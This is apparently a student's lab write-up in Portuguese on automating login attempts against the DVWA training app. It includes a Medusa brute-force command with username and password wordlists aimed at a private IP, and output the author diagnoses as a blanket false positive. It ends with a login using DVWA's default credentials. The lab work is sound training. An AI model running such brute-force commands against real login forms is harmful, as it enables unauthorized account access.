# DVWA — Automação de tentativas no formulário de login

## 1. Verificando a request e o tipo de form (site.png)

Inspecionei o `/dvwa/login.php` no DevTools (Network) pra ver os campos reais do POST antes de atacar: `username`, `password`, `Login` — sem token anti-CSRF.

![verificação do form](site.png)

## 2. Comando do Medusa pra pegar usuário e senha (medusa.png)

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http -t 6 \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' | tee medusa_output.txt
```

**Resultado:**

```
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: admin [SUCCESS]
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: 123456 [SUCCESS]
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: 123456 [SUCCESS]
... (SUCCESS em TODAS as combinações testadas)
```

![medusa (módulo http)](medusa.png)

**Diagnóstico:** o módulo `-M http` é pra autenticação HTTP básica, não entende os parâmetros `PAGE`/`FORM`/`FAIL` (daí os `WARNING: Invalid method`) — por isso ele não lê de verdade a resposta do servidor e marca **tudo** como sucesso. Falso positivo generalizado.

## 3. Login com usuário e senha (login.png)

Com `admin`/`password` (credencial padrão do DVWA) consegui logar no site e configurar `DVWA Security = Low`.

![login bem-sucedido](login.png)
